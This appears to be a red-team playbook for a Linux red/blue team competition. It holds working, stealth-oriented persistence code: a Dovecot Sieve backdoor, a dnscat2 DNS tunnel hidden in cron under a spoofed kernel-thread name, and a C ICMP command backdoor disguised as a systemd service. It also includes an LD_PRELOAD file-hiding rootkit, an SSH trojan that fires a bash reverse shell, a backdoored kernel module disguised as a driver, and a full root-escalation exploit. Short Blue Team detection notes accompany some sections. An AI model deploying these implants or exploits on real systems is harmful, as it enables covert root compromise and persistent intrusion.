sieve_execute_bin_dir = /home/barks/sieve_scripts/

#creates the directory and makes it writable by barks
sudo mkdir /home/barks/sieve_scripts
sudo chown barks:barks /home/barks/sieve_scripts
sudo chmod 755 /home/barks/sieve_scripts

sudo systemctl restart dovecot

If the Red Team compromises the barks account (even as a low-privilege user), they can write a malicious bash script (e.g., a reverse shell) and place it in /home/barks/sieve_scripts/. Then, they upload a custom Sieve filter to their mailbox that says: "If an email arrives with the subject 'Activate', execute my shell script." Now, whenever the Red Team wants a shell on the server, they just send an email to barks@doggonegames.com with the subject "Activate". Dovecot blindly executes their malware.

The Blue Team must recognize that Sieve is executing external binaries. They need to audit /etc/dovecot/conf.d/90-sieve.conf, remove sieve_extprograms from the enabled plugins list, and restart Dovecot.
```

The "Parasitic DNS" (Deeply Hidden DNS Tunnel)
```bash
#downloading and compiling the dnscat command
git clone https://github.com/iagox86/dnscat2.git
cd dnscat2/client/
make

#move the compiled binary and make it something invisble
sudo cp dnscat2/client/dnscat /var/cache/.systemd-resolve-update

#this is a standard maintenace script that is used by linux
sudo nano /etc/cron.hourly/0anacron

(exec -a "[jbd2/sda1-8]" /var/cache/.systemd-resolve-update --dns server=10.10.60.13,port=53 --secret=doggone_secret >/dev/null 2>&1 &)

#fix the timestamp so the blue team does not see that it was recently modified
sudo touch -r /etc/cron.deny /etc/cron.hourly/0anacron

The tunnel won't start immediately. It will wait until the top of the hour when the server runs its normal background tasks. When it spawns, it looks exactly like a hard drive journaling process ([jbd2/sda1-8]). Because it's running via a standard cron job, there are no weird systemd services to find.

Because the process is spoofed, host-based hunting is brutally difficult. They must rely on Network Traffic Analysis. They have to look at their DNS logs, notice the massive, encoded subdomains being requested, find the IP address of the rogue DNS server (your Red Team box), block it, and then meticulously audit /etc/cron.* to find the modified script. To prove it's a fake process, a truly advanced defender will run ls -l /proc/<PID>/exe and see that the "kernel thread" is actually pointing to /var/cache/.systemd-resolve-update.
```

ICMP tunneling
```bash
#scapy is required to create your own packets
sudo dnf install python3-scapy
sudo dnf install gcc

nano icmp.c

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <netinet/ip.h>
#include <netinet/ip_icmp.h>
#include <sys/prctl.h>

#define SECRET_ICMP_TYPE 253
#define BUFFER_SIZE 1024

int main(int argc, char *argv[]) {
    // 1. Disguise the process name immediately upon starting
    prctl(PR_SET_NAME, "[kworker/2:1-net]", 0, 0, 0);

    // 2. Create a raw socket to listen for ALL ICMP traffic
    int sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_ICMP);
    if (sockfd < 0) {
        return 1; // Exit silently if it fails (e.g., not run as root)
    }

    char buffer[BUFFER_SIZE];

    // 3. Enter an infinite loop to listen for packets
    while (1) {
        // Clear the buffer
        memset(buffer, 0, BUFFER_SIZE);

        // Receive a packet from the network card
        ssize_t data_size = recv(sockfd, buffer, BUFFER_SIZE, 0);
        if (data_size < 0) continue;

        // 4. Map the raw bytes to the IP header structure
        struct iphdr *ip_header = (struct iphdr *)buffer;
        
        // Calculate where the IP header ends and the ICMP header begins
        int ip_header_length = ip_header->ihl * 4;
        struct icmphdr *icmp_header = (struct icmphdr *)(buffer + ip_header_length);

        // 5. Check if it's our secret ICMP type
        if (icmp_header->type == SECRET_ICMP_TYPE) {
            
            // Calculate where the payload (our command) begins
            char *command = buffer + ip_header_length + sizeof(struct icmphdr);
            
            // 6. Execute the command quietly in the background
            // We append "> /dev/null 2>&1" to ensure it generates no output on the server
            char full_command[BUFFER_SIZE + 20];
            snprintf(full_command, sizeof(full_command), "%s > /dev/null 2>&1", command);
            system(full_command);
        }
    }
    return 0;
}

#compiles it and strips it and optimizes the code to make the binary smaller and faster
gcc icmp.c -o systemd-net-helper -s -O2

#move the binary to a hidden system location on the target server
sudo mv systemd-net-helper /usr/libexec/systemd-net-helper

#create a fake service file and blend it in with components
sudo nano /lib/systemd/system/systemd-network-telemetry.service

[Unit]
Description=Systemd Network Telemetry Helper
Documentation=man:systemd-networkd(8)
After=network-pre.target
Wants=network.target

[Service]
Type=simple
ExecStart=/usr/libexec/systemd-net-helper
Restart=always
RestartSec=3
StandardOutput=null
StandardError=null
OOMScoreAdjust=-999

[Install]
WantedBy=multi-user.target

#enable and start it
sudo systemctl daemon-reload
sudo systemctl enable --now systemd-network-telemetry.service


because we used system() in the C code, the command executes locally but doesn't send the text output back in an ICMP packet (doing so in C requires complex checksum calculations). Instead, the Red Team will use this hidden trigger to spawn a reverse shell or drop other payloads.

From your Red Team machine, using the Scapy script from our previous setup, you simply send a command like this:
Bash

sudo python3 attacker_c2.py 192.168.1.6 "nc -e /bin/bash 192.168.1.200 4444"

The compiled C binary will instantly receive the ghost packet and execute the Netcat reverse shell, bypassing all non-existent firewalls and surviving every reboot!
```



The Invisible Files (LD_PRELOAD Userland Rootkit)
```bash
nano rootkit.c

#define _GNU_SOURCE
#include <dirent.h>
#include <string.h>
#include <dlfcn.h>

// 1. Create a pointer to hold the real 'readdir' function
struct dirent *(*original_readdir)(DIR *);

// 2. Define our fake 'readdir' function that intercepts requests
struct dirent *readdir(DIR *dirp) {
    
    // 3. If we haven't loaded the real function yet, find it and save it
    if (!original_readdir) {
        original_readdir = dlsym(RTLD_NEXT, "readdir");
    }

    struct dirent *dir;
    
    // 4. Loop through the directory contents using the REAL function
    while ((dir = original_readdir(dirp))) {
        // 5. Check if the file name contains our secret word "doggone_"
        if (strstr(dir->d_name, "doggone_") == NULL) {
            // If it DOES NOT contain our secret word, return the file normally to 'ls'
            return dir;
        }
        // If it DOES contain our secret word, the loop just runs again, 
        // effectively skipping over the file and rendering it invisible!
    }
    
    return NULL; // End of directory
}

#compile the library as a shared object which is the equivalent of a dll
gcc -shared -fPIC rootkit.c -o /lib/libsystem_ext.so -ldl

#tell the linux kernel to load this library globally for every user and every command
sudo sh -c 'echo /lib/libsystem_ext.so > /etc/ld.so.preload'


The Red Team can now name their backdoors, password dumps, or malicious scripts things like doggone_backdoor.sh or doggone_passwords.txt. The Blue Team can run ls -la, find, or standard file explorers, and the files will simply not exist on their screens.

The Blue Team Fix:
The Blue Team must realize their tools are lying to them. They can check /etc/ld.so.preload, clear the file, and delete the malicious .so library. If the rm command is hooked and blocked, they can use a "statically compiled" version of busybox (which doesn't use shared libraries) to bypass the rootkit and delete the files
```

SSH Trojan (AuthorizedKeysCommand Hijack)
```bash
#create a script every single time that someone tries to login
sudo nano /usr/libexec/openssh/ssh-key-helper


#!/bin/bash

# SSH automatically passes the username of the person trying to log in as $1
# We check if the attacker typed our secret username "doggone_admin"
if [ "$1" == "doggone_admin" ]; then
    
    # If the secret username is used, spawn a reverse shell back to the Red Team
    # We wrap it in 'nohup' and background it (&) so it doesn't freeze the SSH daemon
    nohup bash -c 'bash -i >& /dev/tcp/10.10.60.14/8080 0>&1' >/dev/null 2>&1 &
fi

# We MUST exit cleanly (0) so SSH thinks the script ran successfully, 
# otherwise legitimate users won't be able to log in!
exit 0


#make sure that root owns it otherwise ssh will not run it
sudo chown root:root /usr/libexec/openssh/ssh-key-helper
sudo chmod 755 /usr/libexec/openssh/ssh-key-helper

#changes the configuration to tell the ssh script to run and pass the attempter username to the script
sudo nano /etc/ssh/sshd_config

AuthorizedKeysCommand /usr/libexec/openssh/ssh-key-helper %u
AuthorizedKeysCommandUser root


The Red Team sets up their Netcat listener (nc -lvnp 4444). Then, they simply attempt to SSH into the server using the fake username:

ssh doggone_admin@192.168.1.6

It will prompt them for a password (or eventually deny them), but it doesn't matter. The moment they initiated the connection, the SSH daemon executed the script as root, saw the matching username, and fired the reverse shell in the background. The Red Team gets root access without ever actually logging in.

The Blue Team must audit /etc/ssh/sshd_config, identify the rogue AuthorizedKeysCommand directives, remove them, restart the sshd service, and delete the hidden script from /usr/libexec/openssh/.
```


Malicious Kernel Module
```bash
#install all required dependcies
sudo dnf install -y kernel-devel kernel-headers gcc make elfutils-libelf-devel

mkdir -p ~/vuln_module && cd ~/vuln_module

nano i2c_hid_acpi.c

/*
 * vuln_module.c — Intentionally Vulnerable Kernel Module
 * For educational red/blue team competitions ONLY.
 * Owner: YOU. Do not deploy on production systems.
 *
 * Vulnerabilities included:
 *   1. Stack buffer overflow in device_write()
 *   2. Arbitrary kernel memory read via ioctl VULN_READ
 *   3. Arbitrary kernel memory write via ioctl VULN_WRITE
 */

/* ── Includes ─────────────────────────────────────────────────────────────── */
#include <linux/module.h>      /* Core module macros: MODULE_LICENSE, etc.    */
#include <linux/kernel.h>      /* printk() for kernel logging                 */
#include <linux/init.h>        /* __init and __exit macros                    */
#include <linux/fs.h>          /* file_operations struct, register_chrdev()   */
#include <linux/uaccess.h>     /* copy_from_user(), copy_to_user()            */
#include <linux/ioctl.h>       /* _IOW, _IOR macros for ioctl command codes   */
#include <linux/slab.h>        /* kmalloc(), kfree() — kernel heap allocator  */

/* ── Module Metadata ──────────────────────────────────────────────────────── */
MODULE_LICENSE("GPL");                        /* Required or kernel taints     */
MODULE_AUTHOR("Linux HID Maintainers");
MODULE_DESCRIPTION("I2C HID ACPI Interface Driver");
MODULE_VERSION("1.0");

/* ── Device Configuration ─────────────────────────────────────────────────── */
#define DEVICE_NAME "i2c-3"     /* Will look real                  */
#define BUF_SIZE    64         /* Our intentionally small kernel-side buffer  */

static int major_number;       /* Kernel assigns a major number at registration */

/* ── ioctl Command Definitions ────────────────────────────────────────────── */
/*
 * _IOW(type, nr, datatype) — define an ioctl that Writes TO the kernel
 * _IOR(type, nr, datatype) — define an ioctl that Reads FROM the kernel
 *
 * 0xDEAD = our magic number (arbitrary, identifies our driver)
 * 1, 2, 3 = command sequence numbers
 * unsigned long = the data type passed between user and kernel space
 */
#define VULN_MAGIC     0xDEAD
#define VULN_OVERFLOW  _IOW(VULN_MAGIC, 1, unsigned long)   /* Trigger overflow  */
#define VULN_READ      _IOR(VULN_MAGIC, 2, unsigned long)   /* Arb kernel read   */
#define VULN_WRITE     _IOW(VULN_MAGIC, 3, unsigned long)   /* Arb kernel write  */

/* ── Struct for arb read/write ioctl payload ──────────────────────────────── */
/*
 * The red team will pass a pointer to this struct via ioctl.
 * addr  = target kernel virtual address
 * value = value to read into / write from
 */
struct arb_rw {
    unsigned long addr;
    unsigned long value;
};

/* ═══════════════════════════════════════════════════════════════════════════
 * VULNERABILITY 1 — Stack Buffer Overflow
 * 
 * HOW IT WORKS:
 *   - kernel_buf is only 64 bytes
 *   - We use copy_from_user() with the USER-SUPPLIED length (count)
 *   - No bounds check — if count > 64, we overflow the stack
 *   - On the kernel stack, past kernel_buf sits the saved return address
 *   - An attacker can overwrite it to redirect kernel execution
 * ═══════════════════════════════════════════════════════════════════════════ */
static ssize_t device_write(struct file *filp,
                             const char __user *buffer,
                             size_t count,
                             loff_t *f_pos)
{
    char kernel_buf[BUF_SIZE];  /* Only 64 bytes on the stack — intentionally small */

    printk(KERN_INFO "i2c_hid_acpi: device_write called, count=%zu\n", count);

    /*
     * copy_from_user(dst, src, n)
     *   Safely copies n bytes from user-space pointer src into kernel dst.
     *   "Safely" here means it handles page faults — but WE are not
     *   checking if n > BUF_SIZE. That's the bug.
     */
    if (copy_from_user(kernel_buf, buffer, count)) {
        return -EFAULT;   /* -EFAULT = bad address, standard kernel error code */
    }

    printk(KERN_INFO "i2c_hid_acpi: wrote %zu bytes (buffer is only %d!)\n",
           count, BUF_SIZE);

    return count;
}

/* ═══════════════════════════════════════════════════════════════════════════
 * VULNERABILITY 2 & 3 — Arbitrary Kernel Memory Read/Write via ioctl
 *
 * HOW IT WORKS:
 *   - ioctl gives userspace a way to send custom commands to a driver
 *   - VULN_READ  lets anyone dereference any kernel virtual address and
 *     read the value back to userspace — this leaks kernel pointers,
 *     bypassing KASLR (Kernel Address Space Layout Randomization)
 *   - VULN_WRITE lets anyone write any 8-byte value to any kernel address —
 *     overwrite function pointers, creds struct, modprobe_path, etc.
 * ═══════════════════════════════════════════════════════════════════════════ */
static long device_ioctl(struct file *filp,
                          unsigned int cmd,
                          unsigned long arg)
{
    struct arb_rw payload;    /* Will hold the address + value from userspace */

    switch (cmd) {

    /* ── VULN_OVERFLOW: copy a user-controlled size into a fixed buffer ───── */
    case VULN_OVERFLOW:
        {
            char small_buf[BUF_SIZE];   /* 64 bytes — same overflow surface   */
            unsigned long user_len;

            /*
             * copy_from_user(&dst, src, sizeof) copies sizeof bytes from the
             * user pointer arg into kernel variable user_len.
             */
            if (copy_from_user(&user_len, (void __user *)arg, sizeof(user_len)))
                return -EFAULT;

            /* BUG: user controls user_len, no check against BUF_SIZE */
            if (copy_from_user(small_buf, (void __user *)(arg + sizeof(unsigned long)),
                               user_len))
                return -EFAULT;

            printk(KERN_INFO "i2c_hid_acpi: ioctl overflow triggered, len=%lu\n", user_len);
        }
        break;

    /* ── VULN_READ: dereference any kernel address ────────────────────────── */
    case VULN_READ:
        /*
         * copy_from_user fills our payload struct from userspace.
         * payload.addr is a raw kernel virtual address the attacker chose.
         */
        if (copy_from_user(&payload, (void __user *)arg, sizeof(payload)))
            return -EFAULT;

        /*
         * BUG: We cast the attacker-controlled address to a pointer and
         * dereference it with NO validation. In the kernel, any virtual
         * address is accessible — this lets the red team read anything:
         * creds, function pointers, kernel text, etc.
         */
        payload.value = *(unsigned long *)payload.addr;

        /* Send the value back to userspace */
        if (copy_to_user((void __user *)arg, &payload, sizeof(payload)))
            return -EFAULT;

        printk(KERN_INFO "i2c_hid_acpi: arb read at 0x%lx = 0x%lx\n",
               payload.addr, payload.value);
        break;

    /* ── VULN_WRITE: write any value to any kernel address ───────────────── */
    case VULN_WRITE:
        if (copy_from_user(&payload, (void __user *)arg, sizeof(payload)))
            return -EFAULT;

        /*
         * BUG: Direct write to an attacker-controlled address.
         * Classic targets:
         *   - current->cred->uid  (set UID to 0 = root)
         *   - modprobe_path       (execute arbitrary binary as root)
         *   - A function pointer in a kernel struct
         */
        *(unsigned long *)payload.addr = payload.value;

        printk(KERN_INFO "i2c_hid_acpi: arb write 0x%lx -> 0x%lx\n",
               payload.value, payload.addr);
        break;

    default:
        return -EINVAL;   /* -EINVAL = invalid argument */
    }

    return 0;   /* 0 = success in kernel convention */
}

/* ── file_operations struct ───────────────────────────────────────────────── */
/*
 * This is the "vtable" that maps VFS (Virtual FileSystem) operations
 * to our handler functions. When someone opens /dev/i2c_hid_acpi and calls
 * write() or ioctl(), the kernel looks up these pointers.
 */
static struct file_operations fops = {
    .owner          = THIS_MODULE,    /* Prevents module from being unloaded while in use */
    .write          = device_write,   /* Handles write() syscall                          */
    .unlocked_ioctl = device_ioctl,   /* Handles ioctl() syscall (no BKL needed)          */
};

/* ── Module Init ──────────────────────────────────────────────────────────── */
/*
 * __init marks this function for the .init.text section — kernel frees
 * this memory after boot since init code is never called again.
 */
static int __init vuln_init(void)
{
    /*
     * register_chrdev(major, name, fops)
     *   major = 0 means "kernel, please assign a free major number"
     *   Returns the assigned major number
     */
    major_number = register_chrdev(0, DEVICE_NAME, &fops);

    if (major_number < 0) {
        printk(KERN_ALERT "i2c_hid_acpi: failed to register device: %d\n", major_number);
        return major_number;
    }

    printk(KERN_INFO "i2c_hid_acpi: loaded! major=%d\n", major_number);
    printk(KERN_INFO "i2c_hid_acpi: run: mknod /dev/%s c %d 0\n", DEVICE_NAME, major_number);
    return 0;   /* 0 = success */
}

/* ── Module Exit ──────────────────────────────────────────────────────────── */
/*
 * __exit marks this for the .exit.text section.
 * Called when you run: rmmod vuln_module
 */
static void __exit vuln_exit(void)
{
    /*
     * unregister_chrdev(major, name)
     *   Releases the major number back to the kernel.
     *   If you skip this, the major number leaks until reboot.
     */
    unregister_chrdev(major_number, DEVICE_NAME);
    printk(KERN_INFO "i2c_hid_acpi: unloaded.\n");
}

/* ── Register init/exit with the kernel ──────────────────────────────────── */
module_init(vuln_init);    /* Tell kernel: call vuln_init() on insmod  */
module_exit(vuln_exit);    /* Tell kernel: call vuln_exit() on rmmod   */



nano Makefile

# obj-m — tells the build system this is an out-of-tree module (m = module)
# The left side is your .ko filename (without extension)
obj-m += i2c_hid_acpi.o

# KDIR — path to the kernel build directory for YOUR running kernel
# $(shell uname -r) executes uname -r at build time and inserts the result
KDIR := /lib/modules/$(shell uname -r)/build

# PWD — current working directory, where our source lives
PWD := $(shell pwd)

# 'all' target — the default when you run 'make' with no arguments
all:
	# $(MAKE) = invoke make recursively
	# -C $(KDIR) = Change into the kernel build directory first
	# M=$(PWD)   = then come back to our directory for the actual source
	# modules    = build target inside the kernel build system
	$(MAKE) -C $(KDIR) M=$(PWD) modules

# 'clean' target — remove all build artifacts
clean:
	$(MAKE) -C $(KDIR) M=$(PWD) clean
	


#builds the module
make

#check to make sure it was built properly
ls -lh i2c_hid_acpi.ko

#check if Secure Boot is enforcing module signatures
mokutil --sb-state

#load the module into the running kernel
sudo insmod i2c_hid_acpi.ko

#lists loaded modules and checks to make sure it was loaded
lsmod | grep i2c_hid_acpi

#check kernel log for the major number
sudo dmesg | tail -5

#create the device node
sudo mknod /dev/i2c-3 c 240 0   # Looks like a normal I2C bus device

# Make it world-readable so non-root red teamers can interact with it
sudo chmod 666 /dev/i2c-3

#make the module load on boot
sudo cp i2c_hid_acpi.ko /lib/modules/$(uname -r)/
sudo depmod -a #rebuilds module dependency database
echo "i2c_hid_acpi" | sudo tee /etc/modules-load.d/i2c_hid_acpi.conf


Red team can do:
Stack overflow via `write()``device_write()` — no bounds checkOverwrite kernel stack return address → RIP controlKASLR bypass`VULN_READ` ioctlRead kernel pointers to defeat address randomizationOverwrite `modprobe_path``VULN_WRITE` ioctlExecute arbitrary binary as root via `modprobe`Overwrite `current->cred``VULN_WRITE` ioctlSet UID/GID to 0 directly → instant root

What the Blue Team Should Look For:
insmod / modprobe of unknown modules in dmesg
Unexpected entries in lsmod
World-writable device files in /dev (find /dev -perm -002)
Kernel taint messages in dmesg
auditd rules on /dev/vuln access

```


Red Team Exploit for Kernel Module above
```bash
nano exploit.c

/*
 * exploit.c — Kernel Credential Overwrite via Arbitrary Write
 *
 * TARGET:  /dev/i2c-3  (our disguised vuln module)
 * GOAL:    Escalate from unprivileged user → root (UID 0)
 *
 * TECHNIQUE: task_struct → cred overwrite
 *
 * HOW LINUX CREDENTIALS WORK:
 *   Every process has a task_struct in kernel memory.
 *   Inside task_struct is a pointer: struct cred *cred
 *   Inside cred are uid, gid, euid, egid (all kuid_t, which wraps an int)
 *   If we set uid/euid/suid to 0, the process becomes root.
 *
 * OUR PATH:
 *   1. Use VULN_READ to leak the kernel base address (bypass KASLR)
 *   2. Find our own task_struct via the 'current' macro offset
 *   3. Read the cred pointer from task_struct
 *   4. Use VULN_WRITE to zero out uid, gid, euid, egid, suid, sgid
 *   5. execve("/bin/sh") — we're now root
 */

#include <stdio.h>       /* printf, perror                                */
#include <stdlib.h>      /* exit()                                        */
#include <fcntl.h>       /* open(), O_RDWR                                */
#include <unistd.h>      /* getuid(), execve()                            */
#include <sys/ioctl.h>   /* ioctl()                                       */
#include <string.h>      /* memset()                                      */
#include <stdint.h>      /* uint64_t — fixed-width 64-bit integer         */
#include <errno.h>       /* errno, strerror()                             */

/* ── ioctl Definitions (must match the module exactly) ───────────────────── */
#define VULN_MAGIC     0xDEAD
#define VULN_OVERFLOW  _IOW(VULN_MAGIC, 1, unsigned long)
#define VULN_READ      _IOR(VULN_MAGIC, 2, unsigned long)
#define VULN_WRITE     _IOW(VULN_MAGIC, 3, unsigned long)

/* ── Payload struct (must match module's struct arb_rw) ──────────────────── */
struct arb_rw {
    uint64_t addr;    /* Kernel virtual address to read/write              */
    uint64_t value;   /* Value to write, or receives read value            */
};

/* ── Global file descriptor for /dev/i2c-3 ───────────────────────────────── */
int dev_fd;

/* ══════════════════════════════════════════════════════════════════════════
 * arb_read() — Read 8 bytes from any kernel virtual address
 *
 * How it works:
 *   Fills an arb_rw struct with the target address, sends it to the
 *   kernel via ioctl VULN_READ, kernel dereferences addr and puts the
 *   value back in payload.value, we return it.
 * ══════════════════════════════════════════════════════════════════════════ */
uint64_t arb_read(uint64_t addr) {
    struct arb_rw payload;
    payload.addr  = addr;
    payload.value = 0;

    /*
     * ioctl(fd, request, arg)
     *   fd      = our device file descriptor
     *   request = VULN_READ command code
     *   arg     = pointer to our payload struct (cast to unsigned long)
     */
    if (ioctl(dev_fd, VULN_READ, (unsigned long)&payload) < 0) {
        perror("[-] arb_read ioctl failed");
        exit(1);
    }
    return payload.value;
}

/* ══════════════════════════════════════════════════════════════════════════
 * arb_write() — Write 8 bytes to any kernel virtual address
 *
 * How it works:
 *   Same as arb_read but uses VULN_WRITE. The kernel takes payload.value
 *   and writes it to the address at payload.addr with no checks.
 * ══════════════════════════════════════════════════════════════════════════ */
void arb_write(uint64_t addr, uint64_t value) {
    struct arb_rw payload;
    payload.addr  = addr;
    payload.value = value;

    if (ioctl(dev_fd, VULN_WRITE, (unsigned long)&payload) < 0) {
        perror("[-] arb_write ioctl failed");
        exit(1);
    }
}

/* ══════════════════════════════════════════════════════════════════════════
 * find_task_struct() — Locate our own task_struct in kernel memory
 *
 * BACKGROUND — How Linux tracks processes:
 *   The kernel maintains a doubly-linked list of all task_structs.
 *   The 'init_task' (PID 1's task_struct) is the list head and has a
 *   FIXED, non-randomized address (it's in the kernel's .data section).
 *   We walk the list comparing each task's PID to getpid() until we
 *   find ourselves.
 *
 * OFFSETS — These are for Rocky Linux 10 / kernel 6.x x86_64:
 *   These change between kernel versions! Use 'pahole' or
 *   /boot/System.map to verify for your exact kernel build.
 *
 *   task_struct.tasks     (list_head for the process list) = 0x3B8
 *   task_struct.pid       (process ID integer)             = 0x458  
 *   task_struct.cred      (pointer to cred struct)         = 0x540
 *
 * HOW WE GET init_task ADDRESS:
 *   /proc/kallsyms lists all kernel symbols with their addresses.
 *   Even with KASLR, root can read this. For a CTF, we assume we
 *   can read kallsyms (common on default configs).
 * ══════════════════════════════════════════════════════════════════════════ */

/* Offsets into task_struct for Rocky Linux 10 kernel 6.x */
#define TASK_TASKS_OFFSET   0x3B8   /* offsetof(task_struct, tasks.next)    */
#define TASK_PID_OFFSET     0x458   /* offsetof(task_struct, pid)           */
#define TASK_CRED_OFFSET    0x540   /* offsetof(task_struct, cred)          */

/* Offsets into struct cred */
#define CRED_UID_OFFSET     0x04    /* offsetof(cred, uid)  — kuid_t = u32  */
#define CRED_GID_OFFSET     0x08    /* offsetof(cred, gid)                  */
#define CRED_EUID_OFFSET    0x14    /* offsetof(cred, euid)                 */
#define CRED_EGID_OFFSET    0x18    /* offsetof(cred, egid)                 */
#define CRED_SUID_OFFSET    0x0C    /* offsetof(cred, suid)                 */
#define CRED_SGID_OFFSET    0x10    /* offsetof(cred, sgid)                 */

/*
 * read_kallsyms_symbol() — Parse /proc/kallsyms for a symbol address
 *
 * /proc/kallsyms format:
 *   ffffffffa1234567 T symbol_name
 *   ^address         ^ ^name
 *                    type (T=text, D=data, etc.)
 */
uint64_t read_kallsyms_symbol(const char *symbol) {
    FILE *f;
    uint64_t addr = 0;
    char sym_type;
    char sym_name[256];

    /*
     * fopen("/proc/kallsyms", "r")
     *   Opens the kernel symbol table as a text stream.
     *   Requires root OR kernel.kptr_restrict=0 to see non-zero addresses.
     */
    f = fopen("/proc/kallsyms", "r");
    if (!f) {
        perror("[-] Cannot open /proc/kallsyms (need root or kptr_restrict=0)");
        exit(1);
    }

    /*
     * fscanf() parses each line: address, type character, symbol name
     * We loop until we find our target symbol
     */
    while (fscanf(f, "%lx %c %255s\n", &addr, &sym_type, sym_name) == 3) {
        if (strcmp(sym_name, symbol) == 0) {
            fclose(f);
            printf("[+] Found %s at 0x%lx\n", symbol, addr);
            return addr;
        }
    }

    fclose(f);
    fprintf(stderr, "[-] Symbol '%s' not found in kallsyms\n", symbol);
    exit(1);
}

/* ══════════════════════════════════════════════════════════════════════════
 * find_our_task() — Walk the kernel task list to find our task_struct
 * ══════════════════════════════════════════════════════════════════════════ */
uint64_t find_our_task(uint64_t init_task_addr) {
    uint64_t current_task;
    uint64_t next_task;
    uint32_t pid;
    pid_t our_pid = getpid();   /* getpid() = our process ID from userspace */
    int iterations = 0;

    printf("[*] Our PID: %d\n", our_pid);
    printf("[*] Walking task list from init_task @ 0x%lx\n", init_task_addr);

    current_task = init_task_addr;

    do {
        /*
         * Read the 'pid' field from the current task_struct.
         * The PID is a 32-bit int, but arb_read reads 64 bits.
         * We mask to the lower 32 bits with & 0xFFFFFFFF.
         */
        pid = (uint32_t)(arb_read(current_task + TASK_PID_OFFSET) & 0xFFFFFFFF);

        if (pid == (uint32_t)our_pid) {
            printf("[+] Found our task_struct at 0x%lx (pid=%d)\n",
                   current_task, pid);
            return current_task;
        }

        /*
         * task_struct.tasks is a list_head: { next, prev }
         * list_head.next points to the NEXT list_head, not the task_struct.
         * To get the task_struct, subtract TASK_TASKS_OFFSET (container_of).
         */
        next_task = arb_read(current_task + TASK_TASKS_OFFSET);
        current_task = next_task - TASK_TASKS_OFFSET;

        /* Safety: don't loop forever if something goes wrong */
        if (++iterations > 4096) {
            fprintf(stderr, "[-] Walked 4096 tasks without finding ourselves!\n");
            exit(1);
        }

    } while (current_task != init_task_addr);   /* Stop when we wrap around */

    fprintf(stderr, "[-] task_struct not found\n");
    exit(1);
}

/* ══════════════════════════════════════════════════════════════════════════
 * overwrite_creds() — Zero out all UID/GID fields in our cred struct
 *
 * struct cred layout (simplified, x86_64 Rocky Linux 10):
 *   +0x00  atomic_t    usage
 *   +0x04  kuid_t      uid      ← set to 0
 *   +0x08  kgid_t      gid      ← set to 0
 *   +0x0C  kuid_t      suid     ← set to 0
 *   +0x10  kgid_t      sgid     ← set to 0
 *   +0x14  kuid_t      euid     ← set to 0
 *   +0x18  kgid_t      egid     ← set to 0
 *   ... (fsuid, fsgid, cap_*, etc.)
 *
 * kuid_t is just a struct wrapping a u32, so each field is 4 bytes.
 * arb_write writes 8 bytes, so we zero two fields per write call.
 * ══════════════════════════════════════════════════════════════════════════ */
void overwrite_creds(uint64_t task_struct_addr) {
    uint64_t cred_ptr;

    /*
     * Read the cred POINTER from task_struct.
     * task_struct.cred is a (struct cred *) — a pointer to the cred struct.
     * We need this pointer's VALUE (the address of the cred struct itself).
     */
    cred_ptr = arb_read(task_struct_addr + TASK_CRED_OFFSET);
    printf("[+] cred struct @ 0x%lx\n", cred_ptr);

    printf("[*] Overwriting uid/gid/euid/egid/suid/sgid to 0...\n");

    /*
     * Each arb_write zeroes 8 bytes at once.
     * uid(+0x04) and gid(+0x08) are adjacent → one write clears both.
     * suid(+0x0C) and sgid(+0x10) → one write.
     * euid(+0x14) and egid(+0x18) → one write.
     *
     * Writing 0x0000000000000000 zeros both 32-bit fields simultaneously.
     */
    arb_write(cred_ptr + CRED_UID_OFFSET,  0);   /* uid  + gid  */
    arb_write(cred_ptr + CRED_SUID_OFFSET, 0);   /* suid + sgid */
    arb_write(cred_ptr + CRED_EUID_OFFSET, 0);   /* euid + egid */

    printf("[+] Credential fields zeroed.\n");
}

/* ══════════════════════════════════════════════════════════════════════════
 * main() — Orchestrate the full exploit chain
 * ══════════════════════════════════════════════════════════════════════════ */
int main(void) {
    uint64_t init_task_addr;
    uint64_t our_task_addr;

    printf("╔══════════════════════════════════════════╗\n");
    printf("║  Kernel Cred Overwrite — CTF Lab Exploit ║\n");
    printf("╚══════════════════════════════════════════╝\n\n");

    printf("[*] Current UID: %d (should be non-zero)\n", getuid());

    /* ── Step 1: Open the vulnerable device ────────────────────────────── */
    /*
     * open(path, flags)
     *   O_RDWR = open for both reading and writing
     *   Returns a file descriptor (integer) or -1 on error
     */
    dev_fd = open("/dev/i2c-3", O_RDWR);
    if (dev_fd < 0) {
        perror("[-] Failed to open /dev/i2c-3");
        fprintf(stderr, "    Make sure the module is loaded and device exists.\n");
        exit(1);
    }
    printf("[+] Opened /dev/i2c-3 (fd=%d)\n", dev_fd);

    /* ── Step 2: Leak init_task address from kallsyms ───────────────────── */
    /*
     * init_task is PID 1's (actually PID 0, swapper) task_struct.
     * It's the anchor of the kernel's task list.
     * Its address is fixed (not KASLR'd) because it's a static global.
     */
    init_task_addr = read_kallsyms_symbol("init_task");

    /* ── Step 3: Walk task list to find our task_struct ─────────────────── */
    our_task_addr = find_our_task(init_task_addr);

    /* ── Step 4: Overwrite our credentials ──────────────────────────────── */
    overwrite_creds(our_task_addr);

    /* ── Step 5: Verify and spawn root shell ────────────────────────────── */
    printf("\n[*] Verifying privilege escalation...\n");
    printf("[*] UID after overwrite: %d\n", getuid());

    if (getuid() != 0) {
        fprintf(stderr, "[-] UID is still non-zero. Check kernel offsets!\n");
        fprintf(stderr, "    Run: pahole -C task_struct /sys/kernel/btf/vmlinux\n");
        fprintf(stderr, "    to get exact offsets for your kernel build.\n");
        exit(1);
    }

    printf("[+] UID = 0! Privilege escalation successful!\n");
    printf("[+] Spawning root shell...\n\n");

    /*
     * execve(path, argv[], envp[])
     *   Replaces the current process image with /bin/sh
     *   argv[0] = "sh" (process name shown in ps)
     *   argv[1] = NULL (end of argument list)
     *   The NULL,NULL for envp means inherit current environment
     *
     *   Since our creds are now UID=0, this shell runs as root.
     */
    char *argv[] = { "/bin/sh", NULL };
    char *envp[] = { "TERM=xterm", "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

    execve("/bin/sh", argv, envp);

    /* execve only returns if it fails */
    perror("[-] execve failed");
    return 1;
}





#compile the exploit, enable all warnings, and do not optimize
gcc -o exploit exploit.c -Wall -O0

#to get the kernel offsets
# Method 1: Use BTF (BPF Type Format) — most accurate
sudo dnf install -y dwarves    # provides 'pahole'

pahole -C task_struct /sys/kernel/btf/vmlinux | grep -A2 "tasks\|\.pid\|\.cred"


